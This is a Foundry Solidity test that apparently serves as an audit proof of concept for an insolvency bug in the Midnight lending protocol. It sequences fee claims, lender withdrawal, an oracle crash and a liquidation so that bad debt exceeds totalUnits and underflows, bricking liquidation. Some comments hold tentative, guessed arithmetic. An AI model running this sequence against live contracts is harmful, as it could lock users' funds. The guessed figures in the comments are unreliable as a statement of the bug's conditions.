// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.0;

import "./BaseTest.sol";
import {IMidnight, Market, Offer, CollateralParams} from "../src/interfaces/IMidnight.sol";
import "forge-std/console.sol";

contract InsolvencyBrickingPOC is BaseTest {
    function test_InsolvencyBricking() public {
        CollateralParams[] memory collaterals = new CollateralParams[](1);
        uint256 maxLif = _maxLif(LLTV_4, LIQUIDATION_CURSOR_LOW);
        collaterals[0] = CollateralParams({
            token: address(collateralToken1),
            oracle: address(oracle1),
            lltv: LLTV_4, // 0.915e18
            maxLif: maxLif
        });
        Market memory market = Market({
            loanToken: address(loanToken),
            collateralParams: collaterals,
            maturity: block.timestamp + 30 days,
            enterGate: address(0),
            liquidatorGate: address(0),
            rcfThreshold: 1e6
        });
        bytes32 marketId = midnight.toId(market);

        // 1. Set max allowed continuous fee (approx 1% annualized)
        vm.prank(midnight.feeSetter());
        midnight.setDefaultContinuousFee(address(loanToken), uint32(uint256(0.01e18) / uint256(365 days))); 

        // 2. Lender supplies 1000 units
        deal(address(loanToken), lender, 1000e18);
        vm.startPrank(lender);
        loanToken.approve(address(midnight), type(uint256).max);
        Offer memory offer = Offer({
            maker: lender,
            market: market,
            tick: 0,
            group: bytes32(0),
            start: uint32(block.timestamp),
            expiry: uint32(block.timestamp + 100 days),
            maxAssets: 0,
            maxUnits: type(uint256).max,
            buy: true,
            reduceOnly: false,
            receiverIfMakerIsSeller: lender,
            ratifier: address(dummyRatifier),
            callback: address(0),
            callbackData: ""
        });
        vm.stopPrank();

        // 3. Borrower borrows 1000 units (needs ~1100 units collateral for 0.915 LLTV)
        address borrower1 = address(0x111);
        deal(address(collateralToken1), borrower1, 2000e18);
        vm.startPrank(borrower1);
        collateralToken1.approve(address(midnight), type(uint256).max);
        midnight.supplyCollateral(market, 0, 1500e18, borrower1); // Plenty of collateral
        midnight.take(offer, "", 1000e18, borrower1, borrower1, address(0), "");
        vm.stopPrank();

        console.log("Initial totalUnits:", midnight.totalUnits(marketId));

        // 4. Accrue fees over time (30 days)
        vm.warp(block.timestamp + 30 days);
        midnight.updatePosition(market, lender);
        
        uint128 feeCredit = midnight.continuousFeeCredit(marketId);
        console.log("Accrued fee credit:", feeCredit);

        // 5. To claim fees, we need 'withdrawable' assets. Borrower 1 repays a bit or another borrower supplies.
        // Let's just deal some cash to the contract and record it as withdrawable via a dummy repay.
        address borrower2 = address(0x222);
        deal(address(loanToken), borrower2, 1000e18);
        vm.startPrank(borrower2);
        loanToken.approve(address(midnight), type(uint256).max);
        // Borrower 2 "repays" into Lender's credit or just supplies.
        // Easiest is to just have Borrower 1 repay the fee amount.
        vm.stopPrank();
        
        deal(address(loanToken), borrower1, feeCredit);
        vm.startPrank(borrower1);
        loanToken.approve(address(midnight), type(uint256).max);
        midnight.repay(market, feeCredit, borrower1, address(0), "");
        vm.stopPrank();

        console.log("Withdrawable before fee claim:", midnight.withdrawable(marketId));
        console.log("totalUnits before fee claim:", midnight.totalUnits(marketId));

        // 6. Fee claimer claims the accrued fees
        vm.startPrank(midnight.feeClaimer());
        midnight.claimContinuousFee(market, feeCredit, address(this));
        vm.stopPrank();

        console.log("totalUnits after fee claim:", midnight.totalUnits(marketId));

        // 7. Now make Borrower 1's debt bad debt.
        // They have ~1000 debt. Collateral is 1500.
        // Crash price so 1500 collateral is worth only 100 assets.
        oracle1.setPrice(uint256(1e36) * 100 / 1500); 
        
        // 8. Attempt to liquidate Borrower 1.
        // badDebt will be approx 1000 - 100/1.1 = ~910 units.
        // totalUnits is approx 1000 - feeCredit = ~999 units.
        // Wait, totalUnits is still enough here.
        
        // TO TRIGGER THE BUG: We need totalUnits to be SMALLER than badDebt.
        // This happens if lenders have already withdrawn most of their credit.
        // Let's have Borrower 1 repay ALMOST ALL of their debt, and Lender withdraw it.
        
        uint256 largeRepay = 950e18;
        deal(address(loanToken), borrower1, largeRepay);
        vm.startPrank(borrower1);
        midnight.repay(market, largeRepay, borrower1, address(0), "");
        vm.stopPrank();
        
        vm.startPrank(lender);
        midnight.withdraw(market, largeRepay, lender, lender);
        vm.stopPrank();
        
        console.log("totalUnits after lender withdrawal:", midnight.totalUnits(marketId));
        
        // Now Borrower 1 has 50 debt remaining.
        // Accrued fees were, say, 10. Fee claimer took them.
        // totalUnits is now 50 (Alice's remaining credit) - 10 (fees taken) = 40?
        // Wait, if totalUnits < remaining debt, we are in the danger zone.
        
        // Crash price of remaining collateral to 0.
        oracle1.setPrice(0);
        // badDebt = 50.
        // totalUnits = 40.
        // LIQUIDATE -> 40 - 50 -> UNDERFLOW!
        
        console.log("Attempting final liquidation...");
        vm.warp(market.maturity + 1);
        
        vm.prank(borrower2); // liquidator
        midnight.liquidate(
            market,
            0,
            0,
            0, // realize bad debt
            borrower1,
            true,
            borrower2,
            address(0),
            ""
        );
    }
}
